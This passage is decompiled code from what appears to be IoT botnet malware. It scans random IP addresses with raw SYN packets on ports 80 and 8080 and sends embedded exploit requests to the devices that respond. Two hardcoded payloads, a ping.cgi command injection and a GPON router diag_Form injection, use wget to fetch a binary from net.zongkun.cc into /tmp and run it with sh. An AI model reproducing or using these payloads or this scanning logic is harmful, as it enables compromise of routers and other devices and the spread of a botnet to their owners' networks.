                    puVar16[2] = 0;
                    FUN_0002f648(uVar4);
                    puVar16[0x195] = 0;
                    FUN_0001fcb0(puVar11,0x438);
                    break;
                  }
                  FUN_00035324(*puVar16);
                  FUN_00015580(puVar16);
                }
                else {
                  if (iVar7 == -1) {
                    if (*piVar5 != 0xb) goto LAB_00015f58;
                    break;
                  }
                  puVar16[5] = puVar16[5] + iVar7;
                  puVar16[1] = DAT_0009757c;
                  iVar7 = FUN_0001fbbc(puVar11);
                  *(undefined1 *)((int)puVar16 + iVar7 + 0x18) = 0;
                  if (puVar16[2] == 2) {
                    pbVar8 = (byte *)FUN_000329a8(puVar11,&DAT_00078ac8);
                    while (pbVar8 != (byte *)0x0) {
                      uVar9 = FUN_00031e30(pbVar8);
                      FUN_000317c0(pbVar8,pbVar8 + 0xb,uVar9);
                      uVar4 = FUN_00031e30(pbVar8);
                      pbVar13 = pbVar8;
                      if (uVar4 != 0) {
                        do {
                          pbVar12 = pbVar13 + 1;
                          uVar14 = *pbVar13 - 0x20 & 0xff;
                          if ((uVar14 < 0x1c) && ((0x8000005U >> uVar14 & 1) != 0)) {
                            *pbVar13 = 0;
                            uVar4 = FUN_00031e30(pbVar8);
                          }
                          pbVar13 = pbVar12;
                        } while ((uint)((int)pbVar12 - (int)pbVar8) < uVar4);
                      }
                      uVar4 = puVar16[0x195];
                      uVar14 = puVar16[0x114];
                      uVar9 = FUN_00031e00(pbVar8);
                      *(undefined4 *)(uVar14 + uVar4 * 4) = uVar9;
                      puVar16[0x195] = puVar16[0x195] + 1;
                      pbVar8 = (byte *)FUN_000329a8(0,&DAT_00078ac8);
                    }
                  }
                  if ((*(int *)puVar16[0x114] == 0) && (((int *)puVar16[0x114])[1] == 0)) {
                    FUN_00035324(*puVar16);
                    puVar16[2] = 0;
                    *puVar16 = 0xffffffff;
                    FUN_0002f648(puVar16[0x114]);
                    puVar16[0x195] = 0;
                    FUN_0001fcb0(puVar11,0x438);
                  }
                  else {
                    FUN_00035324(*puVar16);
                    *puVar16 = 0xffffffff;
                    puVar16[2] = 3;
                    puVar16[0x195] = 0;
                    FUN_0001fcb0(puVar11,0x438);
                  }
                }
                if (puVar16[2] == 0) break;
                uVar4 = *puVar16;
              } while( true );
            }
          }
          else {
            puVar6 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar7 = FUN_00038090();
            if (iVar7 == 0 && local_730 == 0) {
              if (puVar16[2] == 3) {
                puVar11 = puVar16 + 0x115;
                FUN_0001fc40(puVar11,
                             "GET /ping.cgi?pingIpAddress=google.fr;wget%20http://net.zongkun.cc/TePgjRXMxSUjyFsLL3Mp6kL72IjxXHqhNid3fJ8jwFGNxpqigD2iJd5f1gFIvutI%20-O%20-%3E%20/tmp/jno;sh%20/tmp/jno%27/&sessionKey=1039230114\'$ HTTP/1.1\r\nConnection: keep-alive\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\nUser-Agent: r00ts3c-owned-you\r\n\r\n"
                            );
                uVar17 = puVar2[iVar3 * 0x196];
                uVar9 = FUN_0001fbbc(puVar11);
                FUN_00038424(uVar17,puVar11,uVar9,0x4000,puVar6);
                FUN_0001fcb0(puVar11,0x100);
                FUN_0001fcb0(puVar16 + 6,0x438);
                puVar16[2] = 0;
                FUN_00035324(puVar2[iVar3 * 0x196]);
                puVar2[iVar3 * 0x196] = 0xffffffff;
              }
              else {
                if (puVar16[2] != 4) {
                  uVar4 = FUN_0002ee64(0x100);
                  puVar16[0x114] = uVar4;
                  puVar16[2] = 3;
                  uVar4 = puVar2[iVar3 * 0x196];
                  goto LAB_00015bd8;
                }
                puVar16[2] = 0;
              }
            }
            else {
              FUN_00035324(puVar2[iVar3 * 0x196]);
              puVar2[iVar3 * 0x196] = 0xffffffff;
              puVar16[2] = 0;
            }
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x100);
LAB_000158dc:
      unaff_r6 = piVar15;
      unaff_r8 = DAT_0009757c;
    } while (DAT_0009757c == local_750);
  } while( true );
}

// ---- FUN_00016230 @ 00016230 ----

void FUN_00016230(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_00016334;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x438);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_000975b0;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 3U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 3U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_00016334) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00016338 @ 00016338 ----

void FUN_00016338(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_00016370 @ 00016370 ----
void FUN_00016370(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  byte *pbVar4;
  undefined4 uVar5;
  uint uVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  uint *unaff_r6;
  uint uVar10;
  byte *pbVar11;
  uint *unaff_r8;
  undefined4 *puVar13;
  undefined1 *unaff_r10;
  undefined *unaff_r11;
  uint *puVar14;
  uint uVar15;
  undefined4 *puVar16;
  uint *local_764;
  uint local_760;
  int local_75c;
  int *local_758;
  uint local_754;
  int *local_750;
  uint local_74c;
  uint local_748;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  uint local_698 [32];
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  byte *pbVar12;
  
  local_2c = *DAT_00016df4;
  local_734 = 0;
  DAT_000975e0 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_000975e0 || DAT_000975e0 == -1) {
    if (local_2c != *DAT_00016df4) {
      FUN_00038940();
    }
    return;
  }
  puVar13 = &DAT_0009a6e8;
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_000975b0 = FUN_000330ec(0);
  iVar2 = FUN_000300c0(0x100,0x2b68);
  iVar9 = iVar2 + 8;
  iVar8 = 0;
  DAT_0009a6e0 = iVar2;
  do {
    *(undefined4 *)(iVar9 + iVar8 * 4) = 0;
    *(undefined4 *)(iVar2 + iVar8 * 4) = 0xffffffff;
    *(undefined4 *)(iVar2 + 0x2b64 + iVar8 * 4) = 0;
    iVar8 = iVar8 + 0xada;
  } while (iVar8 != 0xada00);
  local_734 = 0x100;
  iVar8 = FUN_00038790(2,3,6);
  DAT_000975dc = iVar8;
  if (iVar8 != -1) {
    uVar3 = FUN_000353dc(iVar8,3,0);
    FUN_000353dc(iVar8,4,uVar3 | 0x800);
    local_734 = 1;
    iVar8 = FUN_000385e0(DAT_000975dc,0,3,&local_734,4);
    if (iVar8 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_74c = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r10 = &DAT_000975b4;
      unaff_r11 = &DAT_0009625c;
      DAT_000975b4 = 0x45;
      DAT_000975b6 = 0x2800;
      DAT_000975b8 = FUN_0001c3dc();
      DAT_000975c8 = (undefined2)uVar3;
      local_760 = 0xaaaaaaab;
      DAT_000975d4 = DAT_000975d4 & 0xf | 0x50;
      DAT_000975bc = 0x640;
      DAT_000975ca = 0x901f;
      DAT_000975d6 = FUN_0001c3dc();
      unaff_r8 = local_698;
      DAT_000975d5 = DAT_000975d5 | 2;
      local_758 = &DAT_0009a6e8;
      local_748 = 0xffff00;
      goto LAB_00016594;
    }
    FUN_00035324(DAT_000975dc);
  }
  FUN_00022258(0);
LAB_00016d0c:
  pbVar4 = (byte *)FUN_000329a8(local_764,&DAT_00078ac8);
  while (pbVar4 != (byte *)0x0) {
    uVar5 = FUN_00031e30(pbVar4);
    FUN_000317c0(pbVar4,pbVar4 + 0xb,uVar5);
    uVar3 = FUN_00031e30(pbVar4);
    pbVar12 = pbVar4;
    if (uVar3 != 0) {
      do {
        pbVar11 = pbVar12 + 1;
        uVar10 = *pbVar12 - 0x20 & 0xff;
        if ((uVar10 < 0x1c) && ((0x8000005U >> uVar10 & 1) != 0)) {
          *pbVar12 = 0;
          uVar3 = FUN_00031e30(pbVar4);
        }
        pbVar12 = pbVar11;
      } while ((uint)((int)pbVar11 - (int)pbVar4) < uVar3);
    }
    uVar15 = unaff_r6[0x114];
    uVar3 = unaff_r6[0xad9];
    uVar5 = FUN_00031e00(pbVar4);
    uVar10 = unaff_r6[0xad9];
    *(undefined4 *)(uVar15 + uVar3 * 4) = uVar5;
    unaff_r6[0xad9] = uVar10 + 1;
    pbVar4 = (byte *)FUN_000329a8(0,&DAT_00078ac8);
  }
LAB_00016b9c:
  if ((*(int *)unaff_r6[0x114] == 0) && (((int *)unaff_r6[0x114])[1] == 0)) {
    FUN_00035324(*unaff_r6);
    unaff_r6[2] = 0;
    *unaff_r6 = 0xffffffff;
    FUN_0002f648(unaff_r6[0x114]);
    unaff_r6[0xad9] = 0;
    FUN_0001fcb0(local_764,0x438);
  }
  else {
    FUN_00035324(*unaff_r6);
    *unaff_r6 = 0xffffffff;
    unaff_r6[2] = 3;
    unaff_r6[0xad9] = 0;
    FUN_0001fcb0(local_764,0x438);
  }
LAB_00016bdc:
  if (unaff_r6[2] == 0) goto LAB_00016880;
  uVar3 = *unaff_r6;
  do {
    FUN_00035324(uVar3);
    if (unaff_r6[5] == 0x438) {
      FUN_000317c0(local_764,unaff_r6 + 0x16,0x3f8);
      unaff_r6[5] = 0x3f8;
    }
    *local_750 = 0;
    iVar8 = FUN_00016338(*unaff_r6,(int)local_764 + unaff_r6[5],0x438 - unaff_r6[5],0x4000);
    if (iVar8 == 0) {
      *local_750 = 0x68;
LAB_00016b10:
      if (unaff_r6[2] == 3) break;
      FUN_00035324(*unaff_r6);
      uVar3 = unaff_r6[0x114];
      *(undefined4 *)(iVar9 + local_75c) = 0xffffffff;
      unaff_r6[2] = 0;
      FUN_0002f648(uVar3);
      unaff_r6[0xad9] = 0;
      FUN_0001fcb0(local_764,0x438);
    }
    else {
      if (iVar8 != -1) {
        unaff_r6[5] = unaff_r6[5] + iVar8;
        unaff_r6[1] = DAT_000975b0;
        iVar8 = FUN_0001fbbc(local_764);
        *(undefined1 *)((int)unaff_r6 + iVar8 + 0x18) = 0;
        if (unaff_r6[2] != 2) goto LAB_00016b9c;
        goto LAB_00016d0c;
      }
      if (*local_750 != 0xb) goto LAB_00016b10;
    }
LAB_00016880:
    do {
      local_734 = local_734 + 1;
      if (0xff < local_734) {
LAB_00016594:
        uVar3 = DAT_000975b0;
        if (DAT_000975b0 != local_754) {
          local_734 = 0;
          do {
            *unaff_r8 = 0;
            unaff_r8[1] = 0;
            unaff_r8[2] = 0;
            unaff_r8[3] = 0;
            uVar1 = FUN_0001c3dc();
            iVar8 = *local_758;
            *(undefined2 *)(unaff_r10 + 4) = uVar1;
            *(int *)(unaff_r10 + 0xc) = iVar8;
            do {
              uVar10 = thunk_FUN_0002257c();
              uVar15 = FUN_0001c3dc();
              uVar6 = (uint)((ulonglong)uVar10 * (ulonglong)local_760 >> 0x20);
              uVar10 = *(uint *)(unaff_r11 + (uVar10 - ((uVar6 & 0xfffffffe) + (uVar6 >> 1))) * 4);
              uVar6 = uVar10 & 0xff;
            } while (uVar6 == 0 || uVar6 == 0x7f);
            uVar6 = (uVar15 << 0x18 | (uVar15 >> 8 & 0xff) << 0x10 | (uVar15 >> 0x10 & 0xff) << 8 |
                    uVar15 >> 0x18) & local_748;
            *(undefined2 *)(unaff_r10 + 10) = 0;
            *(uint *)(unaff_r10 + 0x10) =
                 (uVar6 & 0xff | uVar15 >> 0x18) << 0x18 | ((uVar6 & 0xff00) >> 8) << 0x10 |
                 ((uVar6 & 0xff0000) >> 0x10) << 8 | (uVar6 | uVar10 << 0x18) >> 0x18;
            uVar1 = FUN_00012e74(unaff_r10,0x14);
            iVar8 = DAT_00016df8;
            *(undefined2 *)(unaff_r10 + 10) = uVar1;
            *(undefined4 *)(unaff_r10 + 0x18) = *(undefined4 *)(unaff_r10 + 0x10);
            *(undefined2 *)(unaff_r10 + 0x24) = 0;
            *(undefined2 *)(unaff_r10 + 0x16) = 0x901f;
            uVar1 = FUN_00012ed4(iVar8 + -0x14,iVar8,0x1400,0x14);
            *(undefined2 *)(unaff_r10 + 0x24) = uVar1;
            local_698[1] = *(uint *)(unaff_r10 + 0x10);
            *(undefined2 *)((int)unaff_r8 + 2) = *(undefined2 *)(unaff_r10 + 0x16);
            *(undefined2 *)unaff_r8 = 2;
            FUN_000384fc(DAT_000975dc,unaff_r10,0x28,0x4000,unaff_r8,0x10);
            local_734 = local_734 + 1;
            local_754 = uVar3;
          } while (local_734 < 0x314);
        }
        local_750 = (int *)FUN_0002165c();
        iVar8 = 0;
        while( true ) {
          do {
            *local_750 = 0;
            uVar3 = FUN_00038344(DAT_000975dc,auStack_618,0x5ea,0x4000,0,0);
            iVar9 = DAT_0009a6e0;
            if (((int)uVar3 < 1) || (*local_750 == 0xb)) goto LAB_000166d4;
          } while ((((uVar3 < 0x28) ||
                    ((((local_608 != *local_758 || (local_60f != '\x06')) || (local_604 != -0x6fe1))
                     || ((local_602 != local_74c || ((local_5f7 & 0x12) != 0x12)))))) ||
                   ((local_5f7 & 5) != 0)) ||
                  (uVar3 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                            (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                  local_60c !=
                  (uVar3 * 0x1000000 | (uVar3 >> 8 & 0xff) << 0x10 | (uVar3 >> 0x10 & 0xff) << 8 |
                  uVar3 >> 0x18)));
          if (0xff < iVar8) break;
          iVar2 = iVar8 * 0x2b68 + DAT_0009a6e0;
          while (*(int *)(iVar2 + 8) != 0) {
            iVar8 = iVar8 + 1;
            iVar2 = iVar2 + 0x2b68;
            if (iVar8 == 0x100) goto LAB_000166d4;
          }
          *(uint *)(iVar2 + 0xc) = local_60c;
          *(undefined2 *)(iVar2 + 0x10) = 0x901f;
          FUN_00016230();
        }
LAB_000166d4:
        FUN_00031a70(auStack_718,0,0x80);
        FUN_00031a70(unaff_r8,0,0x80);
        uVar3 = 0;
        uVar10 = 0;
        local_734 = 0;
        do {
          puVar14 = (uint *)(iVar9 + local_734 * 0x2b68);
          uVar15 = puVar14[2];
          if (uVar15 != 0) {
            if (DAT_000975b0 - puVar14[1] < 6) {
              uVar6 = uVar15;
              if (uVar15 != 1) {
                uVar6 = uVar15 - 3;
              }
              if (uVar6 != 0 && (uVar15 != 1 && uVar15 - 3 != 1)) {
                iVar8 = FUN_000387b0();
                uVar15 = *puVar14;
                if ((int)uVar3 < (int)uVar15) {
                  uVar3 = uVar15;
                }
                auStack_718[iVar8] = auStack_718[iVar8] | 1 << (uVar15 & 0x1f);
              }
              else {
                iVar8 = FUN_000387b0();
                uVar15 = *puVar14;
                if ((int)uVar10 < (int)uVar15) {
                  uVar10 = uVar15;
                }
                local_698[iVar8] = local_698[iVar8] | 1 << (uVar15 & 0x1f);
              }
            }
            else {
              FUN_00035324(*(undefined4 *)(iVar9 + local_734 * 0x2b68));
              *puVar14 = 0xffffffff;
              puVar14[2] = 0;
              FUN_0002f648(puVar14[0x114]);
              puVar14[0xad9] = 0;
              FUN_0001fcb0(puVar14 + 6,0x438);
            }
          }
          local_734 = local_734 + 1;
          iVar9 = DAT_0009a6e0;
        } while (local_734 < 0x100);
        if ((int)uVar3 < (int)uVar10) {
          uVar3 = uVar10;
        }
        local_720 = 0;
        uStack_71c = 0;
        local_728 = 3;
        uStack_724 = 0;
        FUN_00037220(uVar3 + 1,auStack_718,unaff_r8,0,&local_728);
        DAT_000975b0 = FUN_000330ec(0);
        puVar13 = (undefined4 *)0x2b68;
        local_734 = 0;
      }
      iVar9 = DAT_0009a6e0;
      local_75c = (int)puVar13 * local_734;
      unaff_r6 = (uint *)(DAT_0009a6e0 + local_75c);
    } while (*(int *)(DAT_0009a6e0 + local_75c) == -1);
    iVar8 = FUN_000387b0();
    uVar3 = *(uint *)(iVar9 + local_75c);
    if ((local_698[iVar8] & 1 << (uVar3 & 0x1f)) != 0) {
      puVar16 = &local_72c;
      local_72c = 4;
      local_730 = 0;
      iVar8 = FUN_00038090();
      if (iVar8 != 0 || local_730 != 0) {
        FUN_00035324(*(undefined4 *)(iVar9 + local_75c));
        *(undefined4 *)(iVar9 + local_75c) = 0xffffffff;
        unaff_r6[2] = 0;
        goto LAB_00016880;
      }
      if (unaff_r6[2] == 3) {
        puVar14 = unaff_r6 + 0x115;
        FUN_0001fc40(puVar14,
                     "POST /GponForm/diag_Form?images/ HTTP/1.1\r\nUser-Agent: Hello, World\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nXWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox+wget+http://net.zongkun.cc/xGclgUxbvseDDgFZ1hngQVpBNy7cg1NG85e3TM6XVq5GRSth4VcyBYvy0l9uTpfY+-O+/tmp/gaf;sh+/tmp/gaf`&ipv=0"
                    );
        uVar7 = *(undefined4 *)(iVar9 + local_75c);
        uVar5 = FUN_0001fbbc(puVar14);
        FUN_00038424(uVar7,puVar14,uVar5,0x4000,puVar16);
        FUN_0001fcb0(puVar14,5000);
        FUN_0001fcb0(unaff_r6 + 6,0x438);
        unaff_r6[2] = 0;
        FUN_00035324(*(undefined4 *)(iVar9 + local_75c));
        *(undefined4 *)(iVar9 + local_75c) = 0xffffffff;
        goto LAB_00016880;
      }
      if (unaff_r6[2] == 4) {
        unaff_r6[2] = 0;
        goto LAB_00016880;
      }
      uVar3 = FUN_0002ee64(0x100);
      unaff_r6[0x114] = uVar3;
      unaff_r6[2] = 3;
      uVar3 = *(uint *)(iVar9 + local_75c);
    }
    iVar8 = FUN_000387b0(uVar3);
    uVar3 = *(uint *)(iVar9 + local_75c);
    if (((auStack_718[iVar8] & 1 << (uVar3 & 0x1f)) == 0) || (unaff_r6[2] == 0)) goto LAB_00016880;
    local_764 = unaff_r6 + 6;
  } while( true );
  FUN_00035324(*unaff_r6);
  FUN_00016230(unaff_r6);
  goto LAB_00016bdc;
}

// ---- FUN_00016dfc @ 00016dfc ----

void FUN_00016dfc(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_00016f00;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x438);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_000975e4;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 3U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 3U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_00016f00) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_00016f04 @ 00016f04 ----

void FUN_00016f04(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_00016f3c @ 00016f3c ----
void FUN_00016f3c(undefined4 param_1,undefined4 param_2)

{
  uint uVar1;
  undefined2 uVar2;
  undefined4 *puVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  undefined4 *puVar7;
  byte *pbVar8;
  undefined4 uVar9;
  uint *puVar10;
  byte *pbVar11;
  uint uVar13;
  undefined4 uVar14;
  uint *puVar15;
  int *unaff_r8;
  uint *unaff_r9;
  int *piVar16;
  int *piVar17;
  int *unaff_r11;
  uint uVar18;
  undefined1 *local_758;
  uint *local_754;
  int *local_750;
  uint local_74c;
  uint local_748;
  undefined4 *local_744;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  uint local_698 [32];
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  byte *pbVar12;
  
  local_2c = *DAT_000178ec;
  local_734 = 0;
  DAT_00097614 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_00097614 || DAT_00097614 == -1) {
    if (local_2c == *DAT_000178ec) {
      return;
    }
    FUN_00038940();
  }
  puVar15 = &DAT_0009a6e8;
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_000975e4 = FUN_000330ec(0);
  puVar3 = (undefined4 *)FUN_000300c0(0x100,0x658);
  puVar7 = puVar3 + 0x19600;
  DAT_0009a6e0 = puVar3;
  do {
    puVar3[2] = 0;
    *puVar3 = 0xffffffff;
    puVar3[0x195] = 0;
    puVar3 = puVar3 + 0x196;
  } while (puVar3 != puVar7);
  piVar16 = &DAT_00097610;
  local_734 = 0x100;
  iVar4 = FUN_00038790(2,3,6);
  DAT_00097610 = iVar4;
  if (iVar4 != -1) {
    uVar5 = FUN_000353dc(iVar4,3,0);
    FUN_000353dc(iVar4,4,uVar5 | 0x800);
    local_734 = 1;
    iVar6 = FUN_000385e0(DAT_00097610,0,3,&local_734,4);
    if (iVar6 == 0) {
      do {
        uVar5 = FUN_0001c3dc();
        local_748 = uVar5 & 0xffff;
      } while (((uVar5 & 0xff) << 8 | uVar5 >> 8 & 0xff) < 0x400);
      local_758 = &DAT_000975e8;
      unaff_r9 = local_698;
      DAT_000975e8 = 0x45;
      DAT_000975ea = 0x2800;
      DAT_000975ec = FUN_0001c3dc();
      DAT_000975fc = (undefined2)uVar5;
      DAT_00097608 = DAT_00097608 & 0xf | 0x50;
      DAT_000975f0 = 0x640;
      DAT_000975fe = 0x5000;
      DAT_0009760a = FUN_0001c3dc();
      DAT_00097609 = DAT_00097609 | 2;
      local_750 = &DAT_0009a6e8;
      goto LAB_00017128;
    }
    FUN_00035324(DAT_00097610);
  }
  FUN_00022258(0);
LAB_00017814:
  pbVar8 = (byte *)FUN_000329a8(local_754,&DAT_00078ac8);
  while (piVar17 = piVar16, pbVar8 != (byte *)0x0) {
    uVar9 = FUN_00031e30(pbVar8);
    FUN_000317c0(pbVar8,pbVar8 + 0xb,uVar9);
    uVar5 = FUN_00031e30(pbVar8);
    pbVar12 = pbVar8;
    if (uVar5 != 0) {
      do {
        pbVar11 = pbVar12 + 1;
        uVar13 = *pbVar12 - 0x20 & 0xff;
        if ((uVar13 < 0x1c) && ((0x8000005U >> uVar13 & 1) != 0)) {
          *pbVar12 = 0;
          uVar5 = FUN_00031e30(pbVar8);
        }
        pbVar12 = pbVar11;
      } while ((uint)((int)pbVar11 - (int)pbVar8) < uVar5);
    }
    uVar5 = puVar15[0x195];
    uVar13 = puVar15[0x114];
    uVar9 = FUN_00031e00(pbVar8);
    *(undefined4 *)(uVar13 + uVar5 * 4) = uVar9;
    puVar15[0x195] = puVar15[0x195] + 1;
    pbVar8 = (byte *)FUN_000329a8(0,&DAT_00078ac8);
  }
LAB_000176c0:
  piVar16 = unaff_r8;
  if ((*(int *)puVar15[0x114] == 0) && (((int *)puVar15[0x114])[1] == 0)) {
    FUN_00035324(*puVar15);
    puVar15[2] = 0;
    *puVar15 = 0xffffffff;
    FUN_0002f648(puVar15[0x114]);
    puVar15[0x195] = 0;
    FUN_0001fcb0(local_754,0x438);
  }
  else {
    FUN_00035324(*puVar15);
    *puVar15 = 0xffffffff;
    puVar15[2] = 3;
    puVar15[0x195] = 0;
    FUN_0001fcb0(local_754,0x438);
  }
LAB_000176fc:
  if (puVar15[2] == 0) goto LAB_000173fc;
  uVar5 = *puVar15;
  do {
    FUN_00035324(uVar5);
    if (puVar15[5] == 0x438) {
      FUN_000317c0(local_754,puVar15 + 0x16,0x3f8);
      puVar15[5] = 0x3f8;
    }
    *unaff_r11 = 0;
    iVar6 = FUN_00016f04(*puVar15,(int)local_754 + puVar15[5],0x438 - puVar15[5],0x4000);
    if (iVar6 == 0) {
      *unaff_r11 = 0x68;
LAB_00017644:
      if (puVar15[2] == 3) break;
      FUN_00035324(*puVar15);
      uVar5 = puVar15[0x114];
      *(undefined4 *)((int)local_744 + iVar4) = 0xffffffff;
      puVar15[2] = 0;
      FUN_0002f648(uVar5);
      puVar15[0x195] = 0;
      FUN_0001fcb0(local_754,0x438);
    }
    else {
      if (iVar6 != -1) {
        puVar15[5] = puVar15[5] + iVar6;
        puVar15[1] = DAT_000975e4;
        iVar6 = FUN_0001fbbc(local_754);
        *(undefined1 *)((int)puVar15 + iVar6 + 0x18) = 0;
        unaff_r8 = piVar16;
        piVar16 = piVar17;
        if (puVar15[2] == 2) goto LAB_00017814;
        goto LAB_000176c0;
      }
      if (*unaff_r11 != 0xb) goto LAB_00017644;
    }
LAB_000173fc:
    do {
      local_734 = local_734 + 1;
      if (0xff < local_734) {
LAB_00017128:
        uVar5 = DAT_000975e4;
        if (DAT_000975e4 != local_74c) {
          local_734 = 0;
          do {
            *unaff_r9 = 0;
            unaff_r9[1] = 0;
            unaff_r9[2] = 0;
            unaff_r9[3] = 0;
            uVar2 = FUN_0001c3dc();
            iVar4 = *local_750;
            *(undefined2 *)(local_758 + 4) = uVar2;
            *(int *)(local_758 + 0xc) = iVar4;
            do {
              uVar13 = FUN_0001c3dc();
            } while ((uVar13 & 0xff) == 0 || (uVar13 & 0xff) == 0x7f);
            *(uint *)(local_758 + 0x10) = uVar13;
            *(undefined2 *)(local_758 + 10) = 0;
            uVar2 = FUN_00012e74(local_758,0x14);
            uVar9 = DAT_000178f0;
            *(undefined2 *)(local_758 + 10) = uVar2;
            *(undefined4 *)(local_758 + 0x18) = *(undefined4 *)(local_758 + 0x10);
            *(undefined2 *)(local_758 + 0x24) = 0;
            *(undefined2 *)(local_758 + 0x16) = 0x5000;
            uVar2 = FUN_00012ed4(&DAT_000975e8,uVar9,0x1400,0x14);
            *(undefined2 *)(local_758 + 0x24) = uVar2;
            local_698[1] = *(uint *)(local_758 + 0x10);
            *(undefined2 *)((int)unaff_r9 + 2) = *(undefined2 *)(local_758 + 0x16);
            *(undefined2 *)unaff_r9 = 2;
            FUN_000384fc(*piVar16,local_758,0x28,0x4000,unaff_r9,0x10);
            local_734 = local_734 + 1;
            local_74c = uVar5;
          } while (local_734 < 0x314);
        }
        unaff_r11 = (int *)FUN_0002165c();
        iVar4 = 0;
        while( true ) {
          do {
            *unaff_r11 = 0;
            uVar5 = FUN_00038344(*piVar16,auStack_618,0x5ea,0x4000,0,0);
            puVar3 = DAT_0009a6e0;
            if (((int)uVar5 < 1) || (*unaff_r11 == 0xb)) goto LAB_00017258;
          } while ((((uVar5 < 0x28) ||
                    ((((local_608 != *local_750 || (local_60f != '\x06')) || (local_604 != 0x5000))
                     || ((local_602 != local_748 || ((local_5f7 & 0x12) != 0x12)))))) ||
                   ((local_5f7 & 5) != 0)) ||
                  (uVar5 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                            (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                  local_60c !=
                  (uVar5 * 0x1000000 | (uVar5 >> 8 & 0xff) << 0x10 | (uVar5 >> 0x10 & 0xff) << 8 |
                  uVar5 >> 0x18)));
          if (0xff < iVar4) break;
          puVar7 = DAT_0009a6e0 + iVar4 * 0x196;
          while (puVar7[2] != 0) {
            iVar4 = iVar4 + 1;
            puVar7 = puVar7 + 0x196;
            if (iVar4 == 0x100) goto LAB_00017258;
          }
          puVar7[3] = local_60c;
          *(undefined2 *)(puVar7 + 4) = 0x5000;
          FUN_00016dfc();
        }
LAB_00017258:
        FUN_00031a70(auStack_718,0,0x80);
        FUN_00031a70(unaff_r9,0,0x80);
        uVar5 = 0;
        uVar13 = 0;
        local_734 = 0;
        do {
